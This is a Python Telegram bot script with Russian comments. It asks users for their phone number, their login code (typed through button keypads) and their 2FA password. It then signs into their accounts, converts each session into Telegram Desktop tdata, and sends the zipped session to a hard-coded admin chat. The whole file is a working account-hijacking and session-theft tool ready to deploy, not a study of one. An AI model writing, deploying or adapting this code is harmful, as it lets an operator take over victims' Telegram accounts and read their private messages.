# -*- coding: utf-8 -*-
"""
Бот: номер → код кнопками → вход → tdata → ZIP админу.
Асинхронная версия, один event loop, без конфликтов.
"""

import os
import re
import asyncio
import zipfile
from telebot.async_telebot import AsyncTeleBot
from telebot import types
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError, PhoneCodeInvalidError, PhoneCodeExpiredError
import opentele2  # ВАЖНО: импорт ПЕРЕД telethon для cryptg [citation:5]
from opentele2.tl import TelegramClient as OTClient
from opentele2.api import UseCurrentSession

# ==========================================================
BOT_TOKEN = "ВАШ_ТОКЕН_БОТА"
ADMIN_CHAT_ID = 123456789  # ваш числовой ID
# ==========================================================

# Публичная пара Telegram Desktop. opentele2 сам использует её для tdata,
# а Telethon требует её для входа по номеру.
API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"

bot = AsyncTeleBot(BOT_TOKEN)
user_states = {}


async def send_tdata_to_admin(tdata_path: str, info: str):
    zip_name = f"tdata_{info.replace('@', '').replace(' ', '_')}.zip"
    with zipfile.ZipFile(zip_name, "w", zipfile.ZIP_DEFLATED) as zf:
        for root, _, files in os.walk(tdata_path):
            for f in files:
                fp = os.path.join(root, f)
                arc = os.path.relpath(fp, os.path.dirname(tdata_path))
                zf.write(fp, arc)
    with open(zip_name, "rb") as f:
        await bot.send_document(ADMIN_CHAT_ID, f, caption=f"✅ tdata\n👤 {info}")
    os.remove(zip_name)


@bot.message_handler(commands=["start"])
async def start(message):
    user_states[message.chat.id] = {}
    await bot.reply_to(message, "Отправь номер в формате <code>+79991234567</code>", parse_mode="HTML")


@bot.message_handler(func=lambda m: m.text and re.match(r"^\+?\d{10,15}$", m.text.strip()))
async def handle_phone(message):
    phone = message.text.strip()
    if not phone.startswith("+"):
        phone = "+" + phone

    await bot.reply_to(message, "📲 Отправляю код...")

    session_name = f"auth_{message.chat.id}"
    client = TelegramClient(session_name, API_ID, API_HASH)
    await client.connect()

    try:
        if not await client.is_user_authorized():
            sent = await client.send_code_request(phone)
            user_states[message.chat.id] = {
                "phone": phone,
                "client": client,
                "phone_code_hash": sent.phone_code_hash,
                "step": "code",
                "input_code": ""
            }
            markup = types.InlineKeyboardMarkup(row_width=3)
            btns = [types.InlineKeyboardButton(str(i), callback_data=f"code_{i}") for i in range(1, 10)]
            btns += [
                types.InlineKeyboardButton("0", callback_data="code_0"),
                types.InlineKeyboardButton("⌫", callback_data="code_del"),
                types.InlineKeyboardButton("✅", callback_data="code_ok"),
            ]
            markup.add(*btns)
            await bot.send_message(message.chat.id, "🔑 Введи код:", reply_markup=markup)
        else:
            await bot.reply_to(message, "✅ Уже авторизован.")
            await client.disconnect()
    except Exception as e:
        await bot.reply_to(message, f"❌ Ошибка: {e}")
        await client.disconnect()


@bot.callback_query_handler(func=lambda c: c.data.startswith("code_"))
async def handle_code(call):
    chat_id = call.message.chat.id
    state = user_states.get(chat_id)
    if not state or state.get("step") != "code":
        await bot.answer_callback_query(call.id, "Сначала отправь номер.")
        return

    action = call.data.replace("code_", "")
    cur = state.get("input_code", "")

    if action == "del":
        state["input_code"] = cur[:-1]
    elif action == "ok":
        code = state.get("input_code", "")
        if not code:
            await bot.answer_callback_query(call.id, "Введи код.")
            return
        await bot.answer_callback_query(call.id, "Проверяю...")
        await bot.edit_message_text("⏳ Проверяю...", chat_id, call.message.message_id)
        await process_code(chat_id, code)
        return
    else:
        state["input_code"] = cur + action

    display = state.get("input_code", "") or "—"
    await bot.edit_message_text(
        f"🔑 Код: <code>{display}</code>", chat_id, call.message.message_id,
        parse_mode="HTML", reply_markup=call.message.reply_markup
    )
    await bot.answer_callback_query(call.id)


async def process_code(chat_id: int, code: str):
    state = user_states.get(chat_id)
    if not state:
        return
    client = state["client"]
    phone = state["phone"]

    try:
        await client.sign_in(phone, code=code, phone_code_hash=state["phone_code_hash"])
    except SessionPasswordNeededError:
        await bot.send_message(chat_id, "🔐 Включена 2FA. Отправь пароль текстом.")
        state["step"] = "password"
        return
    except (PhoneCodeInvalidError, PhoneCodeExpiredError) as e:
        await bot.send_message(chat_id, f"❌ Неверный/истёкший код: {e}")
        return

    await convert_and_send(chat_id, client)


async def convert_and_send(chat_id: int, client: TelegramClient):
    """Конвертация Telethon-сессии в tdata через opentele2."""
    try:
        me = await client.get_me()
        info = f"@{me.username}" if me.username else f"id:{me.id}"
        await bot.send_message(chat_id, f"✅ Вход: {info}. Сохраняю tdata...")

        session_file = f"auth_{chat_id}.session"

        # opentele2 читает .session, созданный Telethon, и конвертирует в tdata
        # UseCurrentSession = взять текущий auth key, без нового входа [citation:6][citation:8]
        ot = OTClient(session_file)
        await ot.connect()
        tdesk = await ot.ToTDesktop(flag=UseCurrentSession)
        tdata_path = f"tdata_{chat_id}"
        tdesk.SaveTData(tdata_path)
        await ot.disconnect()
        await client.disconnect()

        await send_tdata_to_admin(tdata_path, info)
        await bot.send_message(chat_id, "✅ tdata отправлен админу.")

        user_states.pop(chat_id, None)
        for f in [session_file, f"{session_file}-journal"]:
            if os.path.exists(f):
                os.remove(f)
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка конвертации: {e}")


@bot.message_handler(func=lambda m: user_states.get(m.chat.id, {}).get("step") == "password")
async def handle_password(message):
    chat_id = message.chat.id
    state = user_states.get(chat_id)
    if not state:
        return
    client = state["client"]
    try:
        await client.sign_in(password=message.text.strip())
        await convert_and_send(chat_id, client)
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка пароля: {e}")


@bot.message_handler(func=lambda m: True)
async def fallback(message):
    await bot.reply_to(message, "Отправь номер в формате +79991234567 или /start")


if __name__ == "__main__":
    print("🚀 Бот запущен")
    asyncio.run(bot.infinity_polling(timeout=30, long_polling_timeout=30))